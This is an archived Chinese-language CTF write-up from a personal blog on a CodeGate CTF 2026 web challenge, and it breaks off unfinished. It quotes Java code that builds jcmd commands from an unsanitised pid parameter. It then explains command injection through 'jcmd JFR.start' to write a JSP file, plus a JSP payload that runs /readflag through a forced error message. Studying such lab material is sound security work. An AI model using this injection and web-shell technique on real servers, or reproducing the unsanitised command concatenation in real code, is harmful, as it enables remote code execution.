---
title: CodeGateCTF2026
author: Rusty
blog_name: Rusty_Blog
blog_url: https://blog.rusty1e.top/
source_url: https://blog.rusty1e.top/2026/04/03/CodeGate%20CTF%202026%20%E5%A4%8D%E7%8E%B0
published_at: '2026-04-03'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
- web
- wp
summary: CodeGateCTF2026WEBjuice of Apple, Vegetable, Apricot 题目不复杂，主要就是获取PID，然后拼接进去执行jcmd命令 /api/status?pid= 12String cmd
  = "jcmd " + pid + " VM.version";Process p = Ru...
license: 版权归原作者所有
content_hash: sha256:141b2cd8040f9f480030ea9c218ff191d4f215fd4c87f73236a6059147d835d4
---

> **原文标题**：CodeGateCTF2026
> **作者 / 博客**：Rusty（[Rusty_Blog](https://blog.rusty1e.top/)）
> **原文链接**：<https://blog.rusty1e.top/2026/04/03/CodeGate%20CTF%202026%20%E5%A4%8D%E7%8E%B0>
> **发布日期**：2026-04-03 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## WEB

### juice of Apple, Vegetable, Apricot

![image-20260403165005943](./images/01.webp)

题目不复杂，主要就是获取PID，然后拼接进去执行jcmd命令

/api/status?pid=

```
String cmd = "jcmd " + pid + " VM.version";
Process p = Runtime.getRuntime().exec(cmd);
```

/api/heap?pid=

```
String cmd = "jcmd " + pid + " GC.heap_info";
Process p = Runtime.getRuntime().exec(cmd);
```

/api/threads?pid=

```
String cmd = "jcmd " + pid + " Thread.print";
Process p = Runtime.getRuntime().exec(cmd);
```

pid没有经过处理，是会产生命令注入的，那么我们要想一个办法写文件

我们需要找一个命令，不会让pid后面的字符导致命令报错不执行

`jcmd $pid JFR.start`刚好非常合适，后面多余的参数只会产生WARNING，不会导致命令不执行直接报错退出

![image-20260403170001003](./images/02.webp)

成功写入了jsp文件，那么接下来就要想办法控制jsp的内容

![image-20260403170218489](./images/03.webp)

Oracle官方文档里对JFR.Start的一部分介绍

<https://docs.oracle.com/en/java/javase/17/docs/specs/man/jcmd.html>

```
Event settings and .jfc options can be specified using the following syntax:

option: (Optional) Specifies the option value to modify. To list available options, use the JAVA_HOME/bin/jfr tool.

event-setting: (Optional) Specifies the event setting value to modify. Use the form: #= To add a new event setting, prefix the event name with '+'.

You can specify values for multiple event settings and .jfc options by separating them with a whitespace. In case of a conflict between a parameter and a .jfc option, the parameter will take precedence.
```

题目的.jfr文件在`/opt/java/openjdk/lib/jfr/profile.jfc`

我们看关键部分

```
  <selection name="exceptions" default="errors" label="Exceptions">
    <option label="Off" name="off">off</option>
    <option label="Errors Only" name="errors">errors</option>
    <option label="All Exceptions, including Errors" name="all">all</option>
  </selection>

  <condition name="enable-errors" true="true" false="false">
    <or>
      <test name="exceptions" operator="equal" value="errors"/>
      <test name="exceptions" operator="equal" value="all"/>
    </or>
  </condition>

  <condition name="enable-exceptions" true="true" false="false">
    <test name="exceptions" operator="equal" value="all"/>
  </condition>

<event name="jdk.JavaExceptionThrow">
  <setting name="enabled" control="enable-exceptions">false</setting>
  <setting name="stackTrace">true</setting>
</event>

<event name="jdk.JavaErrorThrow">
  <setting name="enabled" control="enable-errors">true</setting>
  <setting name="stackTrace">true</setting>
</event>
```

根据前面文档里说的`You can specify values for multiple event settings and .jfc options by separating them with a whitespace. In case of a conflict between a parameter and a .jfc option, the parameter will take precedence.`

所以当我们传入settings=profile exceptions=all，配置exceptions的值会被覆盖成all，这会使得`jdk.JavaExceptionThrow`和`jdk.JavaErrorThrow`都被记录

payload中不能出现空格，不然抛出异常的时候会被截断，导致payload不完整，这里随便找个办法获取exec的输出

```
/xxx/<%=java.util.Scanner.class.getConstructor(java.io.InputStream.class).newInstance(java.lang.Runtime.getRuntime().exec("/readflag").getInputStream()).useDelimiter("\\A").next()%>
```

触发报错

```
Invalid character found in the request target [/<%=java.util.Scanner.class.getConstructor(java.io.InputStream.class).newInstance(java.lang.Runtime.getRuntime().exec("/readflag").getInputStream()).useDelimiter("\\A").next()%> ]. The valid characters are defined in RFC 7230 and RFC 3986
```

![image-20260403184619862](./images/04.webp)

到test.jsp里搜索`Invalid character found in the request`

![image-20260403184229020](./images/05.webp)

未完待续….
